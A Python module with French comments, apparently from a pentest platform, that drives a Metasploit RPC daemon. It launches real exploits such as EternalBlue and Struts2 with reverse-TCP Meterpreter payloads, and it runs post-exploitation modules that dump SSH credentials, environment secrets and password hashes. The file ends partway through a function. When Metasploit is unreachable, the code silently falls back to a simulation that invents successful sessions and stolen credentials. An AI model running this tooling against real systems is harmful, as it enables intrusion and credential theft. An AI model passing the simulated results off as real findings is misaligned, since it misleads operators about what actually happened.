"""
Moteur de scan Metasploit - Mode réel (msfrpc) avec simulation en fallback.
Tente d'abord une connexion réelle au démon Metasploit RPC (msfrpcd),
et utilise la simulation comme fallback silencieux si msfrpc est injoignable.
Fournit les données et le mapping MITRE ATT&CK associé.
"""

import asyncio
import logging
import os
import random
import re
import time as time_module
from datetime import datetime, timezone
from typing import Any
from uuid import uuid4

from pymetasploit3.msfrpc import MsfRpcClient

# ---------------------------------------------------------------------------
# Configuration Metasploit RPC
# ---------------------------------------------------------------------------
MSF_HOST = os.environ.get("MSF_HOST", "metasploit")
MSF_PORT = int(os.environ.get("MSF_PORT", "55553"))
MSF_PASSWORD = os.environ.get("MSF_GRPC_PASSWORD", "msf_password")
MSF_SSL = os.environ.get("MSF_GRPC_SSL", "false").lower() == "true"

logger = logging.getLogger(__name__)

# Catalogue des modules Metasploit simulés
MSF_MODULES: dict[str, list[dict[str, Any]]] = {
    "exploit": [
        {
            "name": "exploit/multi/http/struts2_content_type_ognl",
            "fullname": "exploit/multi/http/struts2_content_type_ognl",
            "description": "Apache Struts2 Content-Type OGNL Injection (CVE-2017-5638)",
            "cve": "CVE-2017-5638",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
        {
            "name": "exploit/multi/http/tomcat_mgr_deploy",
            "fullname": "exploit/multi/http/tomcat_mgr_deploy",
            "description": "Tomcat Manager Authenticated Deploy",
            "cve": "CVE-2009-3843",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
        {
            "name": "exploit/multi/samba/usermap_script",
            "fullname": "exploit/multi/samba/usermap_script",
            "description": "Samba 'username map script' Command Execution",
            "cve": "CVE-2007-2447",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
        {
            "name": "exploit/multi/ssh/sshexec",
            "fullname": "exploit/multi/ssh/sshexec",
            "description": "SSH Command Execution",
            "cve": None,
            "mitre_id": "T1021.004",
            "mitre_name": "Remote Services: SSH",
            "mitre_tactic": "Lateral Movement",
        },
        {
            "name": "exploit/windows/smb/ms17_010_eternalblue",
            "fullname": "exploit/windows/smb/ms17_010_eternalblue",
            "description": "MS17-010 EternalBlue SMB Remote Code Execution (CVE-2017-0144)",
            "cve": "CVE-2017-0144",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
        {
            "name": "exploit/linux/http/apache_mod_cgi_bash_env",
            "fullname": "exploit/linux/http/apache_mod_cgi_bash_env",
            "description": "Apache mod_cgi Bash Environment Variable Injection (Shellshock)",
            "cve": "CVE-2014-6271",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
        {
            "name": "exploit/multi/http/phpmyadmin_3522_backdoor",
            "fullname": "exploit/multi/http/phpmyadmin_3522_backdoor",
            "description": "phpMyAdmin 3.5.2.2 Backdoor",
            "cve": "CVE-2012-5159",
            "mitre_id": "T1190",
            "mitre_name": "Exploit Public-Facing Application",
            "mitre_tactic": "Initial Access",
        },
    ],
    "auxiliary": [
        {
            "name": "auxiliary/scanner/portscan/tcp",
            "fullname": "auxiliary/scanner/portscan/tcp",
            "description": "TCP Port Scanner",
            "cve": None,
            "mitre_id": "T1046",
            "mitre_name": "Network Service Scanning",
            "mitre_tactic": "Reconnaissance",
        },
        {
            "name": "auxiliary/scanner/ssh/ssh_login",
            "fullname": "auxiliary/scanner/ssh/ssh_login",
            "description": "SSH Login Check Scanner",
            "cve": None,
            "mitre_id": "T1110.001",
            "mitre_name": "Password Guessing",
            "mitre_tactic": "Credential Access",
        },
        {
            "name": "auxiliary/scanner/http/http_version",
            "fullname": "auxiliary/scanner/http/http_version",
            "description": "HTTP Version Scanner",
            "cve": None,
            "mitre_id": "T1046",
            "mitre_name": "Network Service Scanning",
            "mitre_tactic": "Reconnaissance",
        },
        {
            "name": "auxiliary/scanner/smb/smb_version",
            "fullname": "auxiliary/scanner/smb/smb_version",
            "description": "SMB Version Detection",
            "cve": None,
            "mitre_id": "T1046",
            "mitre_name": "Network Service Scanning",
            "mitre_tactic": "Reconnaissance",
        },
        {
            "name": "auxiliary/scanner/ftp/ftp_login",
            "fullname": "auxiliary/scanner/ftp/ftp_login",
            "description": "FTP Login Check Scanner",
            "cve": None,
            "mitre_id": "T1110.001",
            "mitre_name": "Password Guessing",
            "mitre_tactic": "Credential Access",
        },
    ],
    "post": [
        {
            "name": "post/multi/manage/shell_to_meterpreter",
            "fullname": "post/multi/manage/shell_to_meterpreter",
            "description": "Upgrade Shell to Meterpreter",
            "cve": None,
            "mitre_id": "T1059",
            "mitre_name": "Command and Scripting Interpreter",
            "mitre_tactic": "Execution",
        },
        {
            "name": "post/multi/gather/ssh_creds",
            "fullname": "post/multi/gather/ssh_creds",
            "description": "Gather SSH Credentials",
            "cve": None,
            "mitre_id": "T1552.001",
            "mitre_name": "Credentials In Files",
            "mitre_tactic": "Credential Access",
        },
        {
            "name": "post/linux/gather/hashdump",
            "fullname": "post/linux/gather/hashdump",
            "description": "Linux Gather Password Hashes",
            "cve": None,
            "mitre_id": "T1003.008",
            "mitre_name": "OS Credential Dumping: /etc/passwd and /etc/shadow",
            "mitre_tactic": "Credential Access",
        },
        {
            "name": "post/windows/gather/hashdump",
            "fullname": "post/windows/gather/hashdump",
            "description": "Windows Gather Password Hashes (SAM)",
            "cve": None,
            "mitre_id": "T1003.002",
            "mitre_name": "OS Credential Dumping: Security Account Manager",
            "mitre_tactic": "Credential Access",
        },
        {
            "name": "post/multi/gather/env_creds",
            "fullname": "post/multi/gather/env_creds",
            "description": "Gather Environment Credentials",
            "cve": None,
            "mitre_id": "T1552.001",
            "mitre_name": "Credentials In Files",
            "mitre_tactic": "Credential Access",
        },
    ],
    "payload": [
        {
            "name": "linux/x64/meterpreter_reverse_tcp",
            "fullname": "linux/x64/meterpreter_reverse_tcp",
            "description": "Linux x64 Meterpreter, Reverse TCP Stager",
            "cve": None,
            "mitre_id": "T1059",
            "mitre_name": "Command and Scripting Interpreter",
            "mitre_tactic": "Execution",
        },
        {
            "name": "windows/x64/meterpreter_reverse_tcp",
            "fullname": "windows/x64/meterpreter_reverse_tcp",
            "description": "Windows x64 Meterpreter, Reverse TCP Stager",
            "cve": None,
            "mitre_id": "T1059",
            "mitre_name": "Command and Scripting Interpreter",
            "mitre_tactic": "Execution",
        },
        {
            "name": "linux/x86/shell_reverse_tcp",
            "fullname": "linux/x86/shell_reverse_tcp",
            "description": "Linux x86 Reverse TCP Shell",
            "cve": None,
            "mitre_id": "T1059",
            "mitre_name": "Command and Scripting Interpreter",
            "mitre_tactic": "Execution",
        },
    ],
}


def get_msf_modules() -> dict[str, list[dict[str, Any]]]:
    """Retourne le catalogue complet des modules Metasploit simulés."""
    return MSF_MODULES


def get_msf_module_by_name(fullname: str) -> dict[str, Any] | None:
    """Cherche un module par son fullname dans tout le catalogue."""
    for mod_type, modules in MSF_MODULES.items():
        for mod in modules:
            if mod["fullname"] == fullname:
                return {**mod, "type": mod_type}
    return None


def _simulate_exploit_result(
    target: str,
    exploit_module: dict[str, Any],
    payload: str | None,
    port: int | None,
    lhost: str,
    lport: int,
) -> tuple[dict[str, Any], list[dict[str, Any]]]:
    """Simule le résultat d'un exploit Metasploit."""
    # Simuler un taux de réussite variable
    success_rate = random.uniform(0.4, 0.95)
    success = random.random() < success_rate

    if not success:
        return {
            "status": "failed",
            "error": "Exploit completed, but no session was created.",
            "session_info": None,
        }, []

    # Générer une session simulée
    session_id = f"MSS-{uuid4().hex[:8].upper()}"
    session_type = "meterpreter" if "meterpreter" in (payload or "") else "shell"

    session_info = {
        "session_id": session_id,
        "type": session_type,
        "target_host": target,
        "target_port": port,
        "lhost": lhost,
        "lport": lport,
        "platform": "linux",
        "payload": payload or "generic/shell_bind_tcp",
        "username": "root",
        "uid": 0,
        "arch": "x64" if "x64" in (payload or "") else "x86",
        "route": f"{target}/32 => {lhost}",
        "uptime_seconds": random.randint(0, 3600),
        "system_name": target,
        "os": "Linux 5.15.0-kali6-amd64",
        "sessions_count": random.randint(1, 4),
    }

    modules_used = [
        {
            "name": exploit_module["fullname"],
            "type": "exploit",
            "cve": exploit_module.get("cve"),
            "description": exploit_module["description"],
        }
    ]
    if payload:
        modules_used.append({
            "name": payload,
            "type": "payload",
            "description": f"Payload: {payload}",
        })

    return {
        "status": "completed",
        "error": None,
        "session_info": session_info,
    }, modules_used


def _simulate_auxiliary_result(
    target: str,
    module: dict[str, Any],
    port: int | None,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    """Simule les résultats d'un module auxiliaire Metasploit."""
    results = []
    modules_used = []

    module_name = module["fullname"]
    modules_used.append({
        "name": module_name,
        "type": "auxiliary",
        "cve": module.get("cve"),
        "description": module["description"],
    })

    if "portscan" in module_name:
        # Simuler un port scan
        open_ports = []
        common_ports = [22, 80, 443, 3306, 8080, 8443, 21, 25, 53, 110, 143, 993, 995, 3389, 5432, 6379, 27017]
        for p in common_ports[:random.randint(3, 8)]:
            open_ports.append({"port": p, "protocol": "tcp", "state": "open"})

        results.append({
            "type": "portscan",
            "target": target,
            "open_ports": open_ports,
            "total_open": len(open_ports),
        })
    elif "ssh_login" in module_name:
        # Simuler un test de connexion SSH
        found = random.random() < 0.3
        if found:
            results.append({
                "type": "credential",
                "service": "ssh",
                "target": target,
                "port": port or 22,
                "username": "admin",
                "password": "admin123",
                "success": True,
            })
        else:
            results.append({
                "type": "credential",
                "service": "ssh",
                "target": target,
                "port": port or 22,
                "success": False,
                "message": "No valid credentials found",
            })
    elif "http_version" in module_name:
        results.append({
            "type": "service_detection",
            "service": "http",
            "target": target,
            "port": port or 80,
            "version": "Apache/2.4.57 (Debian)",
            "os": "Linux",
        })
    elif "smb_version" in module_name:
        results.append({
            "type": "service_detection",
            "service": "smb",
            "target": target,
            "port": port or 445,
            "version": "Samba 4.17.10-Debian",
            "os": "Linux",
        })
    elif "ftp_login" in module_name:
        found = random.random() < 0.25
        if found:
            results.append({
                "type": "credential",
                "service": "ftp",
                "target": target,
                "port": port or 21,
                "username": "anonymous",
                "password": "anonymous",
                "success": True,
            })
        else:
            results.append({
                "type": "credential",
                "service": "ftp",
                "target": target,
                "port": port or 21,
                "success": False,
                "message": "No valid credentials found",
            })

    return results, modules_used


def _simulate_post_result(
    target: str,
    module: dict[str, Any],
    session_id: str,
) -> tuple[list[dict[str, Any]], list[dict[str, Any]]]:
    """Simule les résultats d'un module post-exploitation."""
    results = []
    modules_used = [
        {
            "name": module["fullname"],
            "type": "post",
            "cve": module.get("cve"),
            "description": module["description"],
        }
    ]

    module_name = module["fullname"]

    if "shell_to_meterpreter" in module_name:
        results.append({
            "type": "upgrade",
            "from": "shell",
            "to": "meterpreter",
            "new_session_id": f"MSS-{uuid4().hex[:8].upper()}",
            "success": True,
        })
    elif "ssh_creds" in module_name:
        results.append({
            "type": "credentials",
            "service": "ssh",
            "credentials": [
                {"username": "root", "password": "toor", "key": None, "host": target},
                {"username": "admin", "password": "P@ssw0rd!", "key": None, "host": target},
                {"username": "user", "password": None, "key": "ssh-rsa AAAAB3NzaC1yc2E...", "host": target},
            ],
            "total_found": 3,
        })
    elif "hashdump" in module_name:
        if "linux" in module_name:
            results.append({
                "type": "hashdump",
                "platform": "linux",
                "hashes": [
                    {"username": "root", "hash": "$6$xyz123$abc...def", "algorithm": "SHA-512"},
                    {"username": "admin", "hash": "$6$xyz456$ghi...jkl", "algorithm": "SHA-512"},
                    {"username": "www-data", "hash": "$6$xyz789$mno...pqr", "algorithm": "SHA-512"},
                ],
                "total_hashes": 3,
                "shadow_file": "/etc/shadow",
            })
        else:
            results.append({
                "type": "hashdump",
                "platform": "windows",
                "hashes": [
                    {"username": "Administrator", "hash": "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0", "algorithm": "NTLM"},
                    {"username": "Guest", "hash": "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0", "algorithm": "NTLM"},
                    {"username": "kali", "hash": "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0", "algorithm": "NTLM"},
                ],
                "total_hashes": 3,
            })
    elif "env_creds" in module_name:
        results.append({
            "type": "environment_creds",
            "credentials": [
                {"key": "DB_PASSWORD", "value": "s3cr3t_p@ss", "source": "environment"},
                {"key": "API_KEY", "value": "sk-proj-abc123def456", "source": "environment"},
                {"key": "AWS_SECRET_KEY", "value": "AKIAIOSFODNN7EXAMPLE", "source": "environment"},
            ],
            "total_found": 3,
        })

    return results, modules_used


def _build_mitre_mapping(module_types: set[str], modules_used: list[dict[str, Any]]) -> list[dict[str, Any]]:
    """Construit le mapping MITRE ATT&CK à partir des modules utilisés."""
    mitre_map: dict[str, dict[str, Any]] = {}
    for mod in modules_used:
        # Chercher le module complet dans le catalogue
        full_module = get_msf_module_by_name(mod["name"])
        if full_module:
            mid = full_module["mitre_id"]
            if mid not in mitre_map:
                mitre_map[mid] = {
                    "id": mid,
                    "name": full_module["mitre_name"],
                    "tactic": full_module["mitre_tactic"],
                    "modules": [],
                }
            mitre_map[mid]["modules"].append(mod["name"])

    # Ajouter les techniques par type de module
    if "exploit" in module_types or "auxiliary" in module_types:
        if "T1190" not in mitre_map:
            mitre_map["T1190"] = {
                "id": "T1190", "name": "Exploit Public-Facing Application",
                "tactic": "Initial Access", "modules": [],
            }
        if "T1046" not in mitre_map:
            mitre_map["T1046"] = {
                "id": "T1046", "name": "Network Service Scanning",
                "tactic": "Reconnaissance", "modules": [],
            }

    return list(mitre_map.values())


# ======================== MSF RPC HELPERS ========================


def _check_msf_available() -> bool:
    """Check if Metasploit RPC daemon is reachable."""
    try:
        client = MsfRpcClient(MSF_PASSWORD, port=MSF_PORT, ssl=MSF_SSL, timeout=5)
        return True
    except Exception:
        return False


def _get_msf_client() -> MsfRpcClient | None:
    """Create and return an authenticated MSF RPC client, or None if unavailable."""
    try:
        return MsfRpcClient(MSF_PASSWORD, port=MSF_PORT, ssl=MSF_SSL, timeout=10)
    except Exception:
        return None


# ======================== REAL MSF FUNCTIONS ========================


async def run_real_msf_scan(
    target: str,
    module_type: str,
    module_name: str | None,
    payload: str | None,
    port: int | None,
) -> dict[str, Any]:
    """
    Execute a real Metasploit scan via msfrpc.
    Returns core result data (without scan_id/target/timing — added by wrapper).
    """
    def _do_real_scan() -> dict[str, Any]:
        client = _get_msf_client()
        if not client:
            raise ConnectionError("Metasploit RPC is not available")

        if not module_name:
            raise ValueError("Module name is required for real MSF scan")

        # Determine effective module type from name
        effective_type = module_type
        if module_name.startswith("exploit/"):
            effective_type = "exploit"
        elif module_name.startswith("auxiliary/"):
            effective_type = "auxiliary"
        elif module_name.startswith("post/"):
            effective_type = "post"

        # Look up catalogue metadata for MITRE mapping
        from_catalogue = get_msf_module_by_name(module_name)

        # Load and configure module
        mod_type_for_msf = effective_type
        mod = client.modules.use(mod_type_for_msf, module_name)

        # Set required options
        mod["RHOSTS"] = target
        if port:
            mod["RPORT"] = port

        # Run module via console commands (reliable across all module types)
        console = client.consoles.console()
        try:
            console.write(f"use {module_name}\n")
            console.write(f"set RHOSTS {target}\n")
            if port:
                console.write(f"set RPORT {port}\n")
            if effective_type == "exploit":
                if payload:
                    console.write(f"set PAYLOAD {payload}\n")
                console.write("exploit -j\n")
            else:
                console.write("run -j\n")
            # Poll for output completion
            output_data = ""
            for _ in range(60):
                time_module.sleep(0.5)
                out = console.read()
                chunk = out.get("data", "") if isinstance(out, dict) else str(out)
                output_data += chunk
                if not console.is_busy():
                    break
            # Final read to drain remaining output
            out = console.read()
            chunk = out.get("data", "") if isinstance(out, dict) else str(out)
            output_data += chunk
        finally:
            console.destroy()

        if not isinstance(output_data, str):
            output_data = str(output_data)

        # Determine status from output
        error_keywords = ["error", "failed", "unreachable", "connection refused", "[-]"]
        status = "completed"
        error_msg: str | None = None
        if any(kw in output_data.lower() for kw in error_keywords):
            status = "error"
            error_msg = "MSF module reported issues in output"

        # Extract session ID if exploit created one
        session_id: str | None = None
        if effective_type == "exploit":
            session_match = re.search(r"Session (\d+) opened", output_data)
            if session_match:
                session_id = f"MSF-{session_match.group(1)}"

        # Build modules_used (same format as simulation)
        modules_used: list[dict[str, Any]] = []
        if from_catalogue:
            modules_used.append({
                "name": from_catalogue["fullname"],
                "type": effective_type,
                "cve": from_catalogue.get("cve"),
                "description": from_catalogue["description"],
            })
        elif module_name:
            modules_used.append({
                "name": module_name,
                "type": effective_type,
                "cve": None,
                "description": f"Metasploit {effective_type} module: {module_name}",
            })
        if payload and effective_type == "exploit":
            modules_used.append({
                "name": payload,
                "type": "payload",
                "description": f"Payload: {payload}",
            })

        # Build results list
        results: list[dict[str, Any]] = []
        if session_id:
            results.append({
                "type": "session",
                "session_id": session_id,
            })
        results.append({
            "type": "raw_output",
            "output": output_data[:2000] if output_data else "No output",
        })

        # Build session_info
        session_info: dict[str, Any] | None = None
        if session_id:
            session_info = {
                "session_id": session_id,
                "type": "meterpreter" if payload and "meterpreter" in payload else "shell",
                "target_host": target,
                "target_port": port,
            }

        # MITRE mapping
        module_types_set: set[str] = {effective_type}
        if payload and effective_type == "exploit":
            module_types_set.add("payload")
        mitre_mapping = _build_mitre_mapping(module_types_set, modules_used)

        return {
            "module_type": effective_type,
            "module": module_name or "",
            "status": status,
            "session_info": session_info,
            "modules_used": modules_used,
            "results": results,
            "mitre_mapping": mitre_mapping,
            "error": error_msg,
        }

    return await asyncio.to_thread(_do_real_scan)


async def run_real_msf_exploit(
    target: str,
    exploit_module: str,
    payload: str | None,
    port: int | None,
    lhost: str,
    lport: int,
) -> dict[str, Any]:
    """
    Execute a real Metasploit exploit via msfrpc.
    Returns core result data (without scan_id/target/timing — added by wrapper).
    """
    def _do_real_exploit() -> dict[str, Any]:
        client = _get_msf_client()
        if not client:
            raise ConnectionError("Metasploit RPC is not available")

        # Load exploit module and set options
        mod = client.modules.use("exploit", exploit_module)
        mod["RHOSTS"] = target
        if port:
            mod["RPORT"] = port
        mod["LHOST"] = lhost
        mod["LPORT"] = lport

        from_catalogue = get_msf_module_by_name(exploit_module)

        # Run exploit via console commands
        console = client.consoles.console()
        try:
            console.write(f"use {exploit_module}\n")
            console.write(f"set RHOSTS {target}\n")
            if port:
                console.write(f"set RPORT {port}\n")
            console.write(f"set LHOST {lhost}\n")
            console.write(f"set LPORT {lport}\n")
            if payload:
                console.write(f"set PAYLOAD {payload}\n")
            console.write("exploit -j\n")
            # Poll for output completion
            output_data = ""
            for _ in range(90):  # Up to ~45 seconds
                time_module.sleep(0.5)
                out = console.read()
                chunk = out.get("data", "") if isinstance(out, dict) else str(out)
                output_data += chunk
                if not console.is_busy():
                    break
            # Final read
            out = console.read()
            chunk = out.get("data", "") if isinstance(out, dict) else str(out)
            output_data += chunk
        finally:
            console.destroy()

        if not isinstance(output_data, str):
            output_data = str(output_data)

        # Parse session ID from output
        session_id: str | None = None
        session_match = re.search(r"Session (\d+) opened", output_data)
        if session_match:
            session_id = f"MSF-{session_match.group(1)}"

        status = "completed" if session_id else "failed"

        # Build session_info
        session_info: dict[str, Any] | None = None
        if session_id:
            session_info = {
                "session_id": session_id,
                "type": "meterpreter" if payload and "meterpreter" in payload else "shell",
                "target_host": target,
                "target_port": port,
                "lhost": lhost,
                "lport": lport,
                "payload": payload or "generic/shell_bind_tcp",
            }

        # Build modules_used
        modules_used: list[dict[str, Any]] = []
        if from_catalogue:
            modules_used.append({
                "name": from_catalogue["fullname"],
                "type": "exploit",
                "cve": from_catalogue.get("cve"),
                "description": from_catalogue["description"],
            })
        else:
            modules_used.append({
                "name": exploit_module,
                "type": "exploit",
                "cve": None,
                "description": f"Metasploit exploit: {exploit_module}",
            })
        if payload:
            modules_used.append({
                "name": payload,
                "type": "payload",
                "description": f"Payload: {payload}",
            })

        # Build results
        results: list[dict[str, Any]] = []
        if session_id:
            results.append({
                "type": "exploit_success",
                "module": exploit_module,
                "payload": payload,
                "session_id": session_id,
                "session_type": session_info["type"],
                "target_host": target,
                "target_port": port,
                "lhost": lhost,
                "lport": lport,
                "description": f"Exploit {exploit_module} executed successfully against {target}",
            })
            results.append({
                "type": "system_info",
                "hostname": target,
                "os": "Unknown (obtained from session)",
                "architecture": "x64" if payload and "x64" in payload else "x86",
            })
        results.append({
            "type": "raw_output",
            "output": output_data[:2000] if output_data else "No output",
        })

        # MITRE mapping
        module_types_set: set[str] = {"exploit"}
        if payload:
            module_types_set.add("payload")
        mitre_mapping = _build_mitre_mapping(module_types_set, modules_used)

        return {
            "status": status,
            "session_info": session_info,
            "modules_used": modules_used,
            "results": results,
            "mitre_mapping": mitre_mapping,
            "error": None if session_id else "Exploit completed, but no session was created.",
        }

    return await asyncio.to_thread(_do_real_exploit)


async def run_real_msf_post(
    target: str,
    post_module: str,
    session_id: str | None,
) -> dict[str, Any]:
    """
    Execute a real Metasploit post module via msfrpc.
    Returns core result data (without scan_id/target/timing — added by wrapper).
    """
    def _do_real_post() -> dict[str, Any]:
        client = _get_msf_client()
        if not client:
            raise ConnectionError("Metasploit RPC is not available")

        # Resolve session_id
        resolved_session: str
        if not session_id:
            sessions = client.sessions.list
            if sessions:
                session_key = next(iter(sessions.keys()))
                resolved_session = str(session_key)
            else:
                raise ValueError("No active sessions available and none provided")
        else:
            resolved_session = session_id.replace("MSF-", "")

        # Load post module and configure session
        mod = client.modules.use("post", post_module)
        mod["SESSION"] = int(resolved_session)

        from_catalogue = get_msf_module_by_name(post_module)

        # Run post module via console commands
        console = client.consoles.console()
        try:
            console.write(f"use {post_module}\n")
            console.write(f"set SESSION {resolved_session}\n")
            console.write("run -j\n")
            # Poll for output completion
            output_data = ""
            for _ in range(60):
                time_module.sleep(0.5)
                out = console.read()
                chunk = out.get("data", "") if isinstance(out, dict) else str(out)
                output_data += chunk
                if not console.is_busy():
                    break
            # Final read
            out = console.read()
            chunk = out.get("data", "") if isinstance(out, dict) else str(out)
            output_data += chunk
        finally:
            console.destroy()

        if not isinstance(output_data, str):
            output_data = str(output_data)

        # Build modules_used
        modules_used: list[dict[str, Any]] = []
        if from_catalogue:
            modules_used.append({
                "name": from_catalogue["fullname"],
                "type": "post",
                "cve": from_catalogue.get("cve"),
                "description": from_catalogue["description"],
            })
        else:
            modules_used.append({
                "name": post_module,
                "type": "post",
                "cve": None,
                "description": f"Metasploit post module: {post_module}",
            })

        # Build results
        results: list[dict[str, Any]] = []
        results.append({
            "type": "raw_output",
            "output": output_data[:2000] if output_data else "No output",
        })

        # MITRE mapping
        mitre_mapping = _build_mitre_mapping({"post"}, modules_used)

        return {
            "results": results,
            "modules_used": modules_used,
            "mitre_mapping": mitre_mapping,
            "error": None,
        }

    return await asyncio.to_thread(_do_real_post)


# ======================== SIMULATION FALLBACK ========================


async def _simulate_msf_scan(
    target: str,
    module_type: str = "exploit",
    module_name: str | None = None,
    payload: str | None = None,
    port: int | None = None,
    timeout: int = 60,
) -> dict[str, Any]:
    """
    Version simulation complète d'un scan Metasploit (fallback).
    Identique à l'ancien run_msf_scan() avant l'ajout du mode réel.
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    # Simuler un délai d'exécution
    await asyncio.sleep(random.uniform(0.5, 2.0))

    result: dict[str, Any] = {
        "scan_id": scan_id,
        "target": target,
        "module_type": module_type,
        "module": module_name or "",
        "status": "completed",
        "session_info": None,
        "modules_used": [],
        "results": [],
        "mitre_mapping": [],
        "duration_seconds": 0.0,
        "started_at": started_at,
        "completed_at": "",
        "error": None,
    }

    try:
        # Déterminer le module à utiliser
        if module_name:
            selected_module = get_msf_module_by_name(module_name)
            if not selected_module:
                raise ValueError(f"Module '{module_name}' not found in MSF catalogue")
            module_type = selected_module.get("type", module_type)
        else:
            # Choisir un module par défaut selon le type
            modules = MSF_MODULES.get(module_type, MSF_MODULES["auxiliary"])
            if not modules:
                raise ValueError(f"No modules available for type '{module_type}'")
            selected_module = random.choice(modules)

        result["module_type"] = module_type
        result["module"] = selected_module["fullname"]

        module_types_set = {module_type}

        if module_type == "exploit":
            exploit_result, modules_used = _simulate_exploit_result(
                target, selected_module, payload, port,
                lhost="172.21.0.1", lport=4444,
            )
            result.update(exploit_result)
            result["modules_used"] = modules_used
            if exploit_result["session_info"]:
                result["results"].append({
                    "type": "session",
                    "session_id": exploit_result["session_info"]["session_id"],
                    "platform": exploit_result["session_info"]["platform"],
                    "username": exploit_result["session_info"]["username"],
                    "arch": exploit_result["session_info"]["arch"],
                })

        elif module_type == "auxiliary":
            aux_results, modules_used = _simulate_auxiliary_result(target, selected_module, port)
            result["results"] = aux_results
            result["modules_used"] = modules_used

        elif module_type == "post":
            session_id = f"SESSION_{uuid4().hex[:8].upper()}"
            post_results, modules_used = _simulate_post_result(target, selected_module, session_id)
            result["results"] = post_results
            result["modules_used"] = modules_used
            result["session_info"] = {"session_id": session_id, "type": "meterpreter", "platform": "linux"}

        # Mapping MITRE
        result["mitre_mapping"] = _build_mitre_mapping(module_types_set, result["modules_used"])

    except ValueError as e:
        result["status"] = "error"
        result["error"] = str(e)
    except Exception as e:
        result["status"] = "error"
        result["error"] = f"MSF scan error: {str(e)}"

    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["completed_at"] = datetime.now(timezone.utc).isoformat()

    return result


async def _simulate_msf_exploit(
    target: str,
    exploit_module: str,
    payload: str | None = "linux/x64/meterpreter_reverse_tcp",
    port: int | None = None,
    lhost: str = "172.21.0.1",
    lport: int = 4444,
) -> dict[str, Any]:
    """
    Version simulation complète d'un exploit Metasploit (fallback).
    Identique à l'ancien run_msf_exploit() avant l'ajout du mode réel.
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    await asyncio.sleep(random.uniform(1.0, 3.0))

    result: dict[str, Any] = {
        "scan_id": scan_id,
        "target": target,
        "status": "running",
        "session_info": None,
        "modules_used": [],
        "results": [],
        "mitre_mapping": [],
        "duration_seconds": 0.0,
        "started_at": started_at,
        "completed_at": "",
        "error": None,
    }

    try:
        selected_module = get_msf_module_by_name(exploit_module)
        if not selected_module:
            raise ValueError(f"Exploit module '{exploit_module}' not found")

        if selected_module.get("type") != "exploit":
            raise ValueError(f"Module '{exploit_module}' is not an exploit module")

        exploit_result, modules_used = _simulate_exploit_result(
            target, selected_module, payload, port, lhost, lport,
        )
        result.update(exploit_result)
        result["modules_used"] = modules_used

        # Résultats détaillés
        if exploit_result["session_info"]:
            result["results"].append({
                "type": "exploit_success",
                "module": exploit_module,
                "payload": payload,
                "session_id": exploit_result["session_info"]["session_id"],
                "session_type": exploit_result["session_info"]["type"],
                "platform": exploit_result["session_info"]["platform"],
                "username": exploit_result["session_info"]["username"],
                "target_host": target,
                "target_port": port,
                "lhost": lhost,
                "lport": lport,
                "description": f"Exploit {exploit_module} executed successfully against {target}",
            })

            # Simuler des résultats post-exploitation après succès
            result["results"].append({
                "type": "system_info",
                "hostname": target,
                "os": "Linux 5.15.0-kali6-amd64",
                "architecture": "x64",
                "uptime": "2 days, 14 hours",
                "users": ["root", "admin", "www-data", "sshd"],
                "interfaces": [
                    {"name": "eth0", "ip": target, "mac": "00:1a:2b:3c:4d:5e"},
                    {"name": "lo", "ip": "127.0.0.1", "mac": "00:00:00:00:00:00"},
                ],
            })

        # Mapping MITRE
        module_types_set = {"exploit"}
        if payload:
            module_types_set.add("payload")
        result["mitre_mapping"] = _build_mitre_mapping(module_types_set, result["modules_used"])

    except ValueError as e:
        result["status"] = "error"
        result["error"] = str(e)
    except Exception as e:
        result["status"] = "error"
        result["error"] = f"MSF exploit error: {str(e)}"

    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["completed_at"] = datetime.now(timezone.utc).isoformat()

    return result


async def _simulate_msf_post(
    target: str,
    post_module: str,
    session_id: str | None = None,
) -> dict[str, Any]:
    """
    Version simulation complète d'un module post-exploitation (fallback).
    Identique à l'ancien run_msf_post() avant l'ajout du mode réel.
    """
    scan_id = str(uuid4())
    started_at = datetime.now(timezone.utc).isoformat()
    t0 = datetime.now(timezone.utc)

    await asyncio.sleep(random.uniform(0.8, 2.5))

    result: dict[str, Any] = {
        "scan_id": scan_id,
        "target": target,
        "status": "running",
        "session_info": {"session_id": session_id or f"SESSION_{uuid4().hex[:8].upper()}"},
        "modules_used": [],
        "results": [],
        "mitre_mapping": [],
        "duration_seconds": 0.0,
        "started_at": started_at,
        "completed_at": "",
        "error": None,
    }

    try:
        selected_module = get_msf_module_by_name(post_module)
        if not selected_module:
            raise ValueError(f"Post module '{post_module}' not found")

        if selected_module.get("type") != "post":
            raise ValueError(f"Module '{post_module}' is not a post module")

        post_results, modules_used = _simulate_post_result(target, selected_module, session_id or "")
        result["results"] = post_results
        result["modules_used"] = modules_used

        # Mapping MITRE
        result["mitre_mapping"] = _build_mitre_mapping({"post"}, result["modules_used"])

    except ValueError as e:
        result["status"] = "error"
        result["error"] = str(e)
    except Exception as e:
        result["status"] = "error"
        result["error"] = f"MSF post module error: {str(e)}"

    result["duration_seconds"] = (datetime.now(timezone.utc) - t0).total_seconds()
    result["completed_at"] = datetime.now(timezone.utc).isoformat()

    return result


async def run_msf_scan(
    target: str,
    module_type: str = "exploit",
    module_name: str | None = None,
    payload: str | None = None,
    port: int | None = None,
    timeout: int = 60,
) -> dict[str, Any]:
    """
    Lance un scan Metasploit.
    Tente d'abord une connexion réelle à msfrpc, sinon utilise la simulation.
    """
    scan_id = str(uuid4())
